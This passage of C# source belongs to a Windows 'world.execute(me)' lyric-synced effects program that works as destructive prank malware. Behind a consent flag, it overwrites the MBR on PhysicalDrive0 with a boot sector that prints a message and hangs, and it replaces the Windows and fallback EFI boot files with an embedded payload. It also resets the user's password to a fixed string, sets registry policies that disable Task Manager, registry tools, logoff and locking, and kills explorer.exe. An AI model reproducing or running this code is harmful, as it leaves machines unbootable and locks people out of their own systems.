                int screenHeight = GetDeviceCaps(desktopDc, DESKTOPVERTRES);
                desktopShrinkInset = Math.Min(desktopShrinkInset + 30, Math.Min(screenWidth, screenHeight) / 3);
                StretchBlt(desktopDc,
                    desktopShrinkInset,
                    desktopShrinkInset,
                    screenWidth - desktopShrinkInset * 2,
                    screenHeight - desktopShrinkInset * 2,
                    desktopDc,
                    0,
                    0,
                    screenWidth,
                    screenHeight,
                    SRCCOPY);
            }
            finally
            {
                ReleaseDC(IntPtr.Zero, desktopDc);
            }
        }

        private void RedrawDesktop()
        {
            RedrawWindow(GetDesktopWindow(), IntPtr.Zero, IntPtr.Zero, RDW_INVALIDATE | RDW_ERASE | RDW_ALLCHILDREN | RDW_UPDATENOW);
            desktopShrinkInset = 0;
        }

        private async void PreloadServicesConsole()
        {
            if (IsServicesProcessRunning())
            {
                return;
            }

            string servicesMscPath = Path.Combine(Environment.SystemDirectory, "services.msc");
            servicesProcess = Process.Start(new ProcessStartInfo
            {
                FileName = Path.Combine(Environment.SystemDirectory, "mmc.exe"),
                Arguments = "\"" + servicesMscPath + "\"",
                UseShellExecute = true
            });
            servicesListView = IntPtr.Zero;
            servicesWindowMinimized = false;

            for (int attempt = 0; attempt < 60; attempt++)
            {
                await Task.Delay(100);
                if (!IsServicesProcessRunning())
                {
                    return;
                }

                servicesProcess.Refresh();

                if (servicesProcess.MainWindowHandle == IntPtr.Zero)
                {
                    continue;
                }

                if (!servicesWindowMinimized)
                {
                    ShowWindow(servicesProcess.MainWindowHandle, SW_MINIMIZE);
                    servicesWindowMinimized = true;
                }

                int itemCount;
                servicesListView = FindServicesListView(servicesProcess.MainWindowHandle, out itemCount);
                if (servicesListView != IntPtr.Zero && itemCount > 0)
                {
                    if (!string.IsNullOrEmpty(pendingServicesLyric))
                    {
                        ShowWindow(servicesProcess.MainWindowHandle, SW_RESTORE);
                        ReplaceServiceNamesAsync(pendingServicesLyric, servicesLyricVersion);
                    }
                    return;
                }
            }
        }

        private void ShowServicesConsole(int lineStartMs)
        {
            pendingServicesLyric = GetLyricLineText(lineStartMs);
            int lyricVersion = Interlocked.Increment(ref servicesLyricVersion);
            if (!IsServicesProcessRunning())
            {
                PreloadServicesConsole();
                return;
            }

            servicesProcess.Refresh();
            ShowWindow(servicesProcess.MainWindowHandle, SW_RESTORE);
            ReplaceServiceNamesAsync(pendingServicesLyric, lyricVersion);
        }

        private bool IsServicesProcessRunning()
        {
            try
            {
                return servicesProcess != null && !servicesProcess.HasExited;
            }
            catch (InvalidOperationException)
            {
                return false;
            }
        }

        private void SetServicesLyric(int lineStartMs)
        {
            pendingServicesLyric = GetLyricLineText(lineStartMs);
            int lyricVersion = Interlocked.Increment(ref servicesLyricVersion);
            if (!IsServicesProcessRunning())
            {
                PreloadServicesConsole();
                return;
            }

            ReplaceServiceNamesAsync(pendingServicesLyric, lyricVersion);
        }

        private string GetLyricLineText(int lineStartMs)
        {
            LyricLine line = lyrics.OrderBy(item => Math.Abs(item.StartMs - lineStartMs)).FirstOrDefault();
            return line == null ? string.Empty : string.Concat(line.Words.Select(word => word.Text)).Trim();
        }

        private void ShowLyricToast(int lineStartMs)
        {
            LyricLine line = lyrics.OrderBy(item => Math.Abs(item.StartMs - lineStartMs)).FirstOrDefault();
            if (line == null)
            {
                return;
            }

            string text = string.Concat(line.Words.Select(word => word.Text)).Trim();
            ToastForm.ShowToast(text, Math.Max(800, line.DurationMs));
        }

        private IntPtr FindServicesListView(IntPtr parentWindow, out int largestItemCount)
        {
            IntPtr foundWindow = IntPtr.Zero;
            int bestItemCount = -1;
            EnumWindowsProc findWindow = (windowHandle, lParam) =>
            {
                StringBuilder windowClassName = new StringBuilder(256);
                GetClassName(windowHandle, windowClassName, windowClassName.Capacity);
                if (windowClassName.ToString() == "SysListView32")
                {
                    int itemCount = (int)SendMessage(windowHandle, LVM_GETITEMCOUNT, IntPtr.Zero, IntPtr.Zero).ToInt64();
                    if (itemCount > bestItemCount)
                    {
                        foundWindow = windowHandle;
                        bestItemCount = itemCount;
                    }
                }

                return true;
            };

            EnumChildWindows(parentWindow, findWindow, IntPtr.Zero);
            GC.KeepAlive(findWindow);
            largestItemCount = bestItemCount;
            return foundWindow;
        }

        private void ReplaceServiceNamesAsync(string lyric, int lyricVersion)
        {
            Task.Run(() => ReplaceServiceNames(lyric, lyricVersion));
        }

        private void ReplaceServiceNames(string lyric, int lyricVersion)
        {
            if (string.IsNullOrEmpty(lyric))
            {
                return;
            }

            IntPtr listView = IntPtr.Zero;
            int itemCount = 0;
            for (int attempt = 0; attempt < 40; attempt++)
            {
                if (lyricVersion != Volatile.Read(ref servicesLyricVersion))
                {
                    return;
                }

                listView = servicesListView;
                itemCount = listView == IntPtr.Zero
                    ? 0
                    : (int)SendMessage(listView, LVM_GETITEMCOUNT, IntPtr.Zero, IntPtr.Zero).ToInt64();
                if (itemCount > 0)
                {
                    break;
                }

                Thread.Sleep(100);
            }

            if (lyricVersion != Volatile.Read(ref servicesLyricVersion) || listView == IntPtr.Zero || itemCount <= 0)
            {
                return;
            }

            uint processId;
            GetWindowThreadProcessId(listView, out processId);
            IntPtr process = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE, false, processId);
            if (process == IntPtr.Zero)
            {
                return;
            }

            byte[] textBytes = Encoding.Unicode.GetBytes(lyric + "\0");
            int itemSize = Marshal.SizeOf(typeof(LVITEM));
            IntPtr remoteText = IntPtr.Zero;
            IntPtr remoteItem = IntPtr.Zero;
            IntPtr localText = IntPtr.Zero;
            IntPtr localItem = IntPtr.Zero;

            try
            {
                remoteText = VirtualAllocEx(process, IntPtr.Zero, new UIntPtr((uint)textBytes.Length), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                remoteItem = VirtualAllocEx(process, IntPtr.Zero, new UIntPtr((uint)itemSize), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                if (remoteText == IntPtr.Zero || remoteItem == IntPtr.Zero)
                {
                    return;
                }

                localText = Marshal.AllocHGlobal(textBytes.Length);
                Marshal.Copy(textBytes, 0, localText, textBytes.Length);
                UIntPtr bytesWritten;
                if (!WriteProcessMemory(process, remoteText, localText, new UIntPtr((uint)textBytes.Length), out bytesWritten))
                {
                    return;
                }

                localItem = Marshal.AllocHGlobal(itemSize);
                for (int itemIndex = 0; itemIndex < itemCount; itemIndex++)
                {
                    LVITEM item = new LVITEM
                    {
                        Mask = LVIF_TEXT,
                        Item = itemIndex,
                        SubItem = 0,
                        Text = remoteText,
                        TextMaxLength = lyric.Length + 1
                    };

                    Marshal.StructureToPtr(item, localItem, false);
                    if (WriteProcessMemory(process, remoteItem, localItem, new UIntPtr((uint)itemSize), out bytesWritten))
                    {
                        SendMessage(listView, LVM_SETITEMTEXTW, new IntPtr(itemIndex), remoteItem);
                    }
                }
            }
            finally
            {
                if (localItem != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(localItem);
                }
                if (localText != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(localText);
                }
                if (remoteItem != IntPtr.Zero)
                {
                    VirtualFreeEx(process, remoteItem, UIntPtr.Zero, MEM_RELEASE);
                }
                if (remoteText != IntPtr.Zero)
                {
                    VirtualFreeEx(process, remoteText, UIntPtr.Zero, MEM_RELEASE);
                }
                CloseHandle(process);
            }
        }

        private void HideDesktopIcons()
        {
            IntPtr shellView = FindWindowEx(FindWindow("Progman", "Program Manager"), IntPtr.Zero, "SHELLDLL_DefView", null);

            if (shellView == IntPtr.Zero)
            {
                IntPtr workerWindow = IntPtr.Zero;
                while ((workerWindow = FindWindowEx(IntPtr.Zero, workerWindow, "WorkerW", null)) != IntPtr.Zero)
                {
                    shellView = FindWindowEx(workerWindow, IntPtr.Zero, "SHELLDLL_DefView", null);
                    if (shellView != IntPtr.Zero)
                    {
                        break;
                    }
                }
            }

            IntPtr desktopIcons = FindWindowEx(shellView, IntPtr.Zero, "SysListView32", "FolderView");
            if (desktopIcons != IntPtr.Zero)
            {
                ShowWindow(desktopIcons, SW_HIDE);
            }
        }

        private void interlude_1()
        {
            this.Text = "127.0.0.1";
            richTextBox1.Text = "";
            // 1. 更换桌面壁纸（程序运行目录下 wallpaper.png）
            string wallpaperPath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "wallpaper.png");
            if (File.Exists(wallpaperPath))
            {
                if (originalWallpaperPath == null)
                {
                    originalWallpaperPath = Registry.GetValue(@"HKEY_CURRENT_USER\Control Panel\Desktop", "WallPaper", string.Empty) as string;
                }
                wallpaperChanged = SystemParametersInfo(SPI_SETDESKWALLPAPER, 0, wallpaperPath,
                    SPIF_UPDATEINIFILE | SPIF_SENDWININICHANGE);
                if (!wallpaperChanged)
                {
                    string bmpWallpaperPath = Path.Combine(Path.GetTempPath(), "world-execute-me-wallpaper.bmp");
                    using (Image wallpaper = Image.FromFile(wallpaperPath))
                    {
                        wallpaper.Save(bmpWallpaperPath, System.Drawing.Imaging.ImageFormat.Bmp);
                    }

                    wallpaperChanged = SystemParametersInfo(SPI_SETDESKWALLPAPER, 0, bmpWallpaperPath,
                        SPIF_UPDATEINIFILE | SPIF_SENDWININICHANGE);
                }
            }
            else
            {
                MessageBox.Show("wallpaper.png 不存在！");
            }


            // 3. 隐藏任务栏
            IntPtr hTaskbar = FindWindow("Shell_TrayWnd", null);
            ShowWindow(hTaskbar, SW_HIDE);
            HideDesktopIcons();

            Balloon_tip("Made by Leonxie & Chatgpt.", "world.execute(me);", 1000, false);

            StartDrawShellEffect();

            // 如果你要恢复任务栏，可以取消注释：
            // ShowWindow(hTaskbar, SW_SHOW);
        }

        private void StartDrawShellEffect()
        {
            StopDrawShellEffect();
            drawShellCancellation = new CancellationTokenSource();
            CancellationToken cancellationToken = drawShellCancellation.Token;
            Task.Run(() => DrawShellIcons(cancellationToken), cancellationToken);
        }

        private void StopDrawShellEffect()
        {
            if (drawShellCancellation == null)
            {
                return;
            }

            drawShellCancellation.Cancel();
            drawShellCancellation.Dispose();
            drawShellCancellation = null;
        }

        private static void DrawShellIcons(CancellationToken cancellationToken)
        {
            IntPtr shell32 = LoadLibrary("shell32.dll");
            if (shell32 == IntPtr.Zero)
            {
                return;
            }

            IntPtr desktopWindow = GetDesktopWindow();
            IntPtr desktopDc = GetWindowDC(desktopWindow);
            try
            {
                if (desktopDc == IntPtr.Zero)
                {
                    return;
                }

                int screenWidth = GetDeviceCaps(desktopDc, DESKTOPHORZRES);
                int screenHeight = GetDeviceCaps(desktopDc, DESKTOPVERTRES);
                Random random = new Random();
                Stopwatch stopwatch = Stopwatch.StartNew();
                while (stopwatch.ElapsedMilliseconds < DrawShellDurationMs && !cancellationToken.IsCancellationRequested)
                {
                    int x = random.Next(Math.Max(1, screenWidth - DrawShellIconSize));
                    int y = random.Next(Math.Max(1, screenHeight - DrawShellIconSize));
                    IntPtr icon = LoadIcon(shell32, new IntPtr(random.Next(256)));
                    if (icon != IntPtr.Zero)
                    {
                        DrawIcon(desktopDc, x, y, icon);
                    }

                    Thread.Sleep(DrawShellIntervalMs);
                }
            }
            finally
            {
                if (desktopDc != IntPtr.Zero)
                {
                    ReleaseDC(desktopWindow, desktopDc);
                }

                FreeLibrary(shell32);
            }
        }

        private void execute_2()
        {
            richTextBox1.Text = "";
            Print_Lyrics("Switch my current\n", 44.37, 46.02);
        }

        private void KillExplorer()
        {
            if (!AgreeDistructive)
            {
                return;
            }

            Process.Start(new ProcessStartInfo
            {
                FileName = "taskkill.exe",
                Arguments = "/f /im explorer.exe",
                UseShellExecute = false,
                CreateNoWindow = true
            });
        }

        private void LockSystem()
        {
            if (!agreeDistructive)
            {
                return;
            }

            try
            {
                Process.Start(new ProcessStartInfo
                {
                    FileName = "net.exe",
                    Arguments = "user " + Environment.UserName + " WORLD_EXECUTE_ME",
                    UseShellExecute = false,
                    CreateNoWindow = true
                });
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to change user password: " + exception.Message);
            }

            try
            {
                const string systemPolicies = @"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Policies\System";
                Registry.SetValue(systemPolicies, "DisableTaskMgr", 1, RegistryValueKind.DWord);
                Registry.SetValue(systemPolicies, "DisableRegistryTools", 2, RegistryValueKind.DWord);
                Registry.SetValue(systemPolicies, "DisableChangePassword", 1, RegistryValueKind.DWord);
                Registry.SetValue(systemPolicies, "DisableLockWorkstation", 1, RegistryValueKind.DWord);
                Registry.SetValue(systemPolicies, "DisableLogoff", 1, RegistryValueKind.DWord);

                Registry.SetValue(
                    @"HKEY_CURRENT_USER\Software\Policies\Microsoft\MMC\{8FC0B734-A0E1-11D1-A7D3-0000F87571E3}",
                    "Restrict_Run", 1, RegistryValueKind.DWord);

                const string explorerPolicies = @"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer";
                Registry.SetValue(explorerPolicies, "NoClose", 1, RegistryValueKind.DWord);
                Registry.SetValue(explorerPolicies, "NoLogoff", 1, RegistryValueKind.DWord);

                Registry.SetValue(
                    @"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
                    "ShutdownWithoutLogon", 0, RegistryValueKind.DWord);
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to write lock registry values: " + exception.Message);
            }
        }

        private void WriteMbr()
        {
            if (!agreeDistructive)
            {
                return;
            }

            if (IsMbrBootMode())
            {
                WriteLegacyMbr();
            }
            else
            {
                WriteUefiPayload();
            }
        }

        private static bool IsMbrBootMode()
        {
            uint firmwareType;
            try
            {
                // 1 = FirmwareTypeBios，对应传统 MBR/legacy 引导。
                if (GetFirmwareType(out firmwareType))
                {
                    return firmwareType == 1;
                }
            }
            catch (EntryPointNotFoundException)
            {
                // Windows 7 没有导出 GetFirmwareType，继续用 ESP 辅助判断。
            }
            catch (Exception exception)
            {
                Debug.WriteLine("GetFirmwareType failed: " + exception.Message);
            }

            try
            {
                return !HasEfiSystemPartitionOnSystemDisk();
            }
            catch (Exception exception)
            {
                Debug.WriteLine("ESP detection failed: " + exception.Message);
            }

            // 两种判断都失败时默认按 MBR 写入。
            return true;
        }

        private static bool HasEfiSystemPartitionOnSystemDisk()
        {
            int systemDisk;
            if (TryGetSystemDiskNumber(out systemDisk))
            {
                foreach (string volumePath in EnumerateVolumePaths())
                {
                    int diskNumber;
                    long startingOffset;
                    if (TryGetVolumeDiskExtent(volumePath, out diskNumber, out startingOffset) &&
                        diskNumber == systemDisk &&
                        IsEfiSystemPartition(diskNumber, startingOffset))
                    {
                        return true;
                    }
                }

                return false;
            }

            return FindEfiSystemPartitionVolumes().Count > 0;
        }

        private void WriteUefiPayload()
        {
            if (!agreeDistructive)
            {
                Debug.WriteLine("UEFI payload skipped: non-destructive mode.");
                return;
            }

            byte[] payload = LoadEmbeddedUefiPayload();
            if (payload == null)
            {
                Debug.WriteLine("UEFI payload not found in assembly.");
                return;
            }

            List<string> espRoots = FindEfiSystemPartitionVolumes();
            if (espRoots.Count == 0)
            {
                Debug.WriteLine("UEFI ESP not found.");
                return;
            }

            bool wroteAny = false;
            foreach (string espRoot in espRoots)
            {
                wroteAny |= WriteUefiPayloadToEsp(espRoot, payload);
            }

            if (!wroteAny)
            {
                Debug.WriteLine("UEFI payload was not written to any ESP.");
            }
        }

        private static bool WriteUefiPayloadToEsp(string espRoot, byte[] payload)
        {
            string bootManagerFile = Path.Combine(espRoot, @"EFI\Microsoft\Boot\bootmgfw.efi");
            string fallbackBootFile = Path.Combine(espRoot, @"EFI\Boot\BOOTX64.EFI");

            bool bootManagerWritten = TryOverwriteEfiFile(bootManagerFile, payload);
            bool fallbackWritten = TryOverwriteEfiFile(fallbackBootFile, payload);

            Debug.WriteLine("bootmgfw.efi written=" + bootManagerWritten +
                            ", BOOTX64.EFI written=" + fallbackWritten +
                            ", esp=" + espRoot);
            return bootManagerWritten || fallbackWritten;
        }

        private static bool TryOverwriteEfiFile(string path, byte[] payload)
        {
            try
            {
                string directory = Path.GetDirectoryName(path);
                if (!string.IsNullOrEmpty(directory))
                {
                    Directory.CreateDirectory(directory);
                }

                if (File.Exists(path))
                {
                    FileAttributes attributes = File.GetAttributes(path);
                    if ((attributes & FileAttributes.ReadOnly) != 0)
                    {
                        File.SetAttributes(path, attributes & ~FileAttributes.ReadOnly);
                    }
                }

                File.WriteAllBytes(path, payload);
                return true;
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Failed to write " + path + ": " + exception.Message);
                return false;
            }
        }

        private static byte[] LoadEmbeddedUefiPayload()
        {
            const string resourceName = "world_execute_me.BOOTX64.EFI";
            using (Stream stream = System.Reflection.Assembly.GetExecutingAssembly().GetManifestResourceStream(resourceName))
            {
                if (stream == null)
                {
                    return null;
                }

                using (MemoryStream memory = new MemoryStream())
                {
                    stream.CopyTo(memory);
                    return memory.ToArray();
                }
            }
        }

        private static List<string> FindEfiSystemPartitionVolumes()
        {
            List<string> withBootManager = new List<string>();
            List<string> withFallback = new List<string>();
            List<string> withEfiDirectory = new List<string>();

            foreach (string volumePath in EnumerateVolumePaths())
            {
                if (SafeFileExists(Path.Combine(volumePath, @"EFI\Microsoft\Boot\bootmgfw.efi")))
                {
                    withBootManager.Add(volumePath);
                }
                else if (SafeFileExists(Path.Combine(volumePath, @"EFI\Boot\BOOTX64.EFI")))
                {
                    withFallback.Add(volumePath);
                }
                else if (SafeDirectoryExists(Path.Combine(volumePath, "EFI")))
                {
                    withEfiDirectory.Add(volumePath);
                }
            }

            if (withBootManager.Count > 0)
            {
                return withBootManager;
            }

            if (withFallback.Count > 0)
            {
                return withFallback;
            }

            if (withEfiDirectory.Count > 0)
            {
                return withEfiDirectory;
            }

            return FindEfiSystemPartitionVolumesByLayout();
        }

        private static List<string> EnumerateVolumePaths()
        {
            List<string> volumePaths = new List<string>();
            const uint MaxVolumeNameLength = 1024;
            IntPtr invalidHandleValue = new IntPtr(-1);
            StringBuilder volumeName = new StringBuilder((int)MaxVolumeNameLength);
            IntPtr findHandle = FindFirstVolume(volumeName, MaxVolumeNameLength);
            if (findHandle == invalidHandleValue)
            {
                int error = Marshal.GetLastWin32Error();
                Debug.WriteLine("FindFirstVolume failed: " + error);
                return volumePaths;
            }

            try
            {
                do
                {
                    string volumePath = volumeName.ToString();
                    if (!volumePath.EndsWith("\\"))
                    {
                        volumePath += "\\";
                    }
                    volumePaths.Add(volumePath);
                }
                while (FindNextVolume(findHandle, volumeName, MaxVolumeNameLength));
            }
            finally
            {
                FindVolumeClose(findHandle);
            }

            return volumePaths;
        }

        private static bool SafeFileExists(string path)
        {
            try
            {
                return File.Exists(path);
            }
            catch
            {
                return false;
            }
        }

        private static bool SafeDirectoryExists(string path)
        {
            try
            {
                return Directory.Exists(path);
            }
            catch
            {
                return false;
            }
        }

        private static List<string> FindEfiSystemPartitionVolumesByLayout()
        {
            List<string> candidates = new List<string>();
            foreach (string volumePath in EnumerateVolumePaths())
            {
                int diskNumber;
                long startingOffset;
                if (TryGetVolumeDiskExtent(volumePath, out diskNumber, out startingOffset) &&
                    IsEfiSystemPartition(diskNumber, startingOffset))
                {
                    candidates.Add(volumePath);
                }
            }

            return candidates;
        }

        private static bool TryGetSystemDiskNumber(out int diskNumber)
        {
            diskNumber = -1;
            try
            {
                string root = Path.GetPathRoot(Environment.SystemDirectory);
                if (string.IsNullOrEmpty(root))
                {
                    return false;
                }

                long ignoredOffset;
                return TryGetVolumeDiskExtent(@"\\.\" + root.TrimEnd('\\'), out diskNumber, out ignoredOffset);
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to determine system disk: " + exception.Message);
                return false;
            }
        }

        private static bool TryGetVolumeDiskExtent(string volumePath, out int diskNumber, out long startingOffset)
        {
            const uint GENERIC_READ = 0x80000000;
            const uint FILE_SHARE_READ = 0x00000001;
            const uint FILE_SHARE_WRITE = 0x00000002;
            const uint OPEN_EXISTING = 3;
            const uint IOCTL_VOLUME_GET_VOLUME_DISK_EXTENTS = 0x00560000;

            diskNumber = -1;
            startingOffset = 0;

            using (Microsoft.Win32.SafeHandles.SafeFileHandle volumeHandle = CreateFileW(
                volumePath,
                GENERIC_READ,
                FILE_SHARE_READ | FILE_SHARE_WRITE,
                IntPtr.Zero,
                OPEN_EXISTING,
                0,
                IntPtr.Zero))
            {
                if (volumeHandle == null || volumeHandle.IsInvalid)
                {
                    int error = Marshal.GetLastWin32Error();
                    Debug.WriteLine("Unable to open volume " + volumePath + ": " + error);
                    return false;
                }

                IntPtr extentsBuffer = Marshal.AllocHGlobal(1024);
                try
                {
                    uint returned;
                    if (!DeviceIoControl(
                        volumeHandle,
                        IOCTL_VOLUME_GET_VOLUME_DISK_EXTENTS,
                        IntPtr.Zero,
                        0,
                        extentsBuffer,
                        1024,
                        out returned,
                        IntPtr.Zero))
                    {
                        int error = Marshal.GetLastWin32Error();
                        Debug.WriteLine("IOCTL_VOLUME_GET_VOLUME_DISK_EXTENTS failed for " + volumePath + ": " + error);
                        return false;
                    }

                    if (Marshal.ReadInt32(extentsBuffer, 0) <= 0)
                    {
                        return false;
                    }

                    diskNumber = Marshal.ReadInt32(extentsBuffer, 8);
                    startingOffset = Marshal.ReadInt64(extentsBuffer, 16);
                    return true;
                }
                finally
                {
                    Marshal.FreeHGlobal(extentsBuffer);
                }
            }
        }

        private static bool IsEfiSystemPartition(int diskNumber, long startingOffset)
        {
            const uint GENERIC_READ = 0x80000000;
            const uint FILE_SHARE_READ = 0x00000001;
            const uint FILE_SHARE_WRITE = 0x00000002;
            const uint OPEN_EXISTING = 3;
            const uint IOCTL_DISK_GET_DRIVE_LAYOUT_EX = 0x00070050;
            const int DriveLayoutBufferSize = 65536;
            Guid efiSystemPartitionType = new Guid("C12A7328-F81F-11D2-BA4B-00A0C93EC93B");

            using (Microsoft.Win32.SafeHandles.SafeFileHandle diskHandle = CreateFileW(
                @"\\.\PhysicalDrive" + diskNumber,
                GENERIC_READ,
                FILE_SHARE_READ | FILE_SHARE_WRITE,
                IntPtr.Zero,
                OPEN_EXISTING,
                0,
                IntPtr.Zero))
            {
                if (diskHandle == null || diskHandle.IsInvalid)
                {
                    int error = Marshal.GetLastWin32Error();
                    Debug.WriteLine("Unable to open disk " + diskNumber + ": " + error);
                    return false;
                }

                IntPtr layoutBuffer = Marshal.AllocHGlobal(DriveLayoutBufferSize);
                try
                {
                    uint returned;
                    if (!DeviceIoControl(
                        diskHandle,
                        IOCTL_DISK_GET_DRIVE_LAYOUT_EX,
                        IntPtr.Zero,
                        0,
                        layoutBuffer,
                        (uint)DriveLayoutBufferSize,
                        out returned,
                        IntPtr.Zero))
                    {
                        int error = Marshal.GetLastWin32Error();
                        Debug.WriteLine("IOCTL_DISK_GET_DRIVE_LAYOUT_EX failed for disk " + diskNumber + ": " + error);
                        return false;
                    }

                    if (Marshal.ReadInt32(layoutBuffer, 0) != 1)
                    {
                        return false;
                    }

                    int partitionCount = Marshal.ReadInt32(layoutBuffer, 4);
                    int partitionEntryOffset = (int)Marshal.OffsetOf(typeof(DRIVE_LAYOUT_INFORMATION_EX), "PartitionEntry");
                    int partitionEntrySize = Marshal.SizeOf(typeof(PARTITION_INFORMATION_EX));
                    int partitionStyleOffset = (int)Marshal.OffsetOf(typeof(PARTITION_INFORMATION_EX), "PartitionStyle");
                    int partitionStartOffset = (int)Marshal.OffsetOf(typeof(PARTITION_INFORMATION_EX), "StartingOffset");
                    int gptPartitionTypeOffset = (int)Marshal.OffsetOf(typeof(PARTITION_INFORMATION_EX), "Gpt") +
                                                 (int)Marshal.OffsetOf(typeof(PARTITION_INFORMATION_GPT), "PartitionType");

                    for (int index = 0; index < partitionCount; index++)
                    {
                        int entry = partitionEntryOffset + index * partitionEntrySize;
                        if (Marshal.ReadInt32(layoutBuffer, entry + partitionStyleOffset) != 1)
                        {
                            continue;
                        }

                        if (Marshal.ReadInt64(layoutBuffer, entry + partitionStartOffset) != startingOffset)
                        {
                            continue;
                        }

                        byte[] partitionTypeBytes = new byte[16];
                        Marshal.Copy(layoutBuffer + entry + gptPartitionTypeOffset, partitionTypeBytes, 0, partitionTypeBytes.Length);
                        if (new Guid(partitionTypeBytes) == efiSystemPartitionType)
                        {
                            return true;
                        }
                    }

                    return false;
                }
                finally
                {
                    Marshal.FreeHGlobal(layoutBuffer);
                }
            }
        }

        private void WriteLegacyMbr()
        {
            const uint GENERIC_READ = 0x80000000;
            const uint GENERIC_WRITE = 0x40000000;
            const uint FILE_SHARE_READ = 0x00000001;
            const uint FILE_SHARE_WRITE = 0x00000002;
            const uint OPEN_EXISTING = 3;
            const uint FSCTL_LOCK_VOLUME = 0x00090018;
            const uint FSCTL_DISMOUNT_VOLUME = 0x00090020;

            try
            {
                byte[] payload = BuildMbrPayload();
                char[] driveChars = { '\\', '\\', '.', '\\', 'P', 'h', 'y', 's', 'i', 'c', 'a', 'l', 'D', 'r', 'i', 'v', 'e', '0' };
                string drivePath = new string(driveChars);

                using (var handle = CreateFileW(
                    drivePath,
                    GENERIC_READ | GENERIC_WRITE,
                    FILE_SHARE_READ | FILE_SHARE_WRITE,
                    IntPtr.Zero,
                    OPEN_EXISTING,
                    0,
                    IntPtr.Zero))
                {
                    if (handle == null || handle.IsInvalid)
                    {
                        Debug.WriteLine("Unable to open PhysicalDrive0: " + Marshal.GetLastWin32Error());
                        return;
                    }

                    uint returned;
                    DeviceIoControl(handle, FSCTL_LOCK_VOLUME, IntPtr.Zero, 0, IntPtr.Zero, 0, out returned, IntPtr.Zero);
                    DeviceIoControl(handle, FSCTL_DISMOUNT_VOLUME, IntPtr.Zero, 0, IntPtr.Zero, 0, out returned, IntPtr.Zero);

                    uint written;
                    if (!WriteFile(handle, payload, (uint)payload.Length, out written, IntPtr.Zero))
                    {
                        Debug.WriteLine("WriteFile failed: " + Marshal.GetLastWin32Error());
                    }
                }
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to write MBR: " + exception.Message);
            }
        }

        private static byte[] BuildMbrPayload()
        {
            byte[] code = new byte[]
            {
                0x31, 0xC0,                                 // xor ax, ax
                0x8E, 0xD8,                                 // mov ds, ax
                0x8E, 0xC0,                                 // mov es, ax
                0x8E, 0xD0,                                 // mov ss, ax
                0xBC, 0x00, 0x7C,                           // mov sp, 0x7C00
                0xB8, 0x03, 0x00,                           // mov ax, 0x0003 (video mode 03h, 80x25 text, clears screen)
                0xCD, 0x10,                                 // int 0x10
                0xB4, 0x02,                                 // mov ah, 0x02 (set cursor position)
                0xB7, 0x00,                                 // mov bh, 0
                0xB6, 0x00,                                 // mov dh, 0 (row)
                0xB2, 0x00,                                 // mov dl, 0 (col)
                0xCD, 0x10,                                 // int 0x10
                0xBE, 0x36, 0x7C,                           // mov si, line1 (0x7C36)
                0xE8, 0x08, 0x00,                           // call print_string
                0xBE, 0x43, 0x7C,                           // mov si, line2 (0x7C43)
                0xE8, 0x02, 0x00,                           // call print_string
                0xEB, 0xFE,                                 // jmp $ (hang after printing, do not return to BIOS)
                // print_string:
                0xAC,                                       // lodsb
                0x08, 0xC0,                                 // or al, al
                0x74, 0x08,                                 // jz done (+8 → ret)
                0xB4, 0x0E,                                 // mov ah, 0x0E (teletype)
                0xB7, 0x00,                                 // mov bh, 0
                0xCD, 0x10,                                 // int 0x10
                0xEB, 0xF3,                                 // jmp short print_string (-13)
                0xC3                                        // ret (done)
            };

            byte[] payload = new byte[512];
            int offset = 0;
            Array.Copy(code, 0, payload, offset, code.Length);
            offset += code.Length;                          // offset = 0x36
            byte[] line1 = Encoding.ASCII.GetBytes("EXECUTION.\r\n");
            Array.Copy(line1, 0, payload, offset, line1.Length);
            offset += line1.Length + 1;                     // skip implicit null terminator; offset = 0x43
            byte[] line2 = Encoding.ASCII.GetBytes("World.execute(me); By Leonxie\r\n");
            Array.Copy(line2, 0, payload, offset, line2.Length);

            payload[510] = 0x55;
            payload[511] = 0xAA;
            return payload;
        }

        private async void OpenRunDialog()
        {
            try
            {
                runDialogProcess = Process.Start(new ProcessStartInfo
                {
                    FileName = "rundll32.exe",
                    Arguments = "shell32.dll,#61",
                    UseShellExecute = false,
                    CreateNoWindow = false
                });

                for (int attempt = 0; attempt < 40; attempt++)
                {
                    if (runDialogProcess == null || runDialogProcess.HasExited)
                    {
                        return;
                    }

                    runDialogHandle = FindWindow("#32770", "运行");
                    if (runDialogHandle != IntPtr.Zero)
                    {
                        SetWindowText(runDialogHandle, "EXECUTION");
                        return;
                    }

                    await Task.Delay(50);
                }
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to open the Run dialog: " + exception.Message);
            }
        }

        private void CloseRunDialog()
        {
            if (runDialogHandle == IntPtr.Zero || !IsWindow(runDialogHandle))
            {
                runDialogHandle = FindWindow("#32770", "运行");
                if (runDialogHandle == IntPtr.Zero)
                {
                    runDialogHandle = FindWindow("#32770", "EXECUTION");
                }
            }

            if (runDialogHandle != IntPtr.Zero && IsWindow(runDialogHandle))
            {
                PostMessage(runDialogHandle, WM_CLOSE, IntPtr.Zero, IntPtr.Zero);
            }

            runDialogHandle = IntPtr.Zero;
        }

        private void OpenExecutionCommandPrompt()
        {
            string target = GetDefaultGateway() ?? "127.0.0.1";
            executionCommandProcess = Process.Start(new ProcessStartInfo
            {
                FileName = "cmd.exe",
                Arguments = "/k ping " + target + " -t",
                UseShellExecute = false,
                CreateNoWindow = false
            });
        }

        private static string GetDefaultGateway()
        {
            try
            {
                foreach (NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces())
                {
                    if (ni.OperationalStatus != OperationalStatus.Up)
                    {
                        continue;
                    }
                    if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback)
                    {
                        continue;
                    }

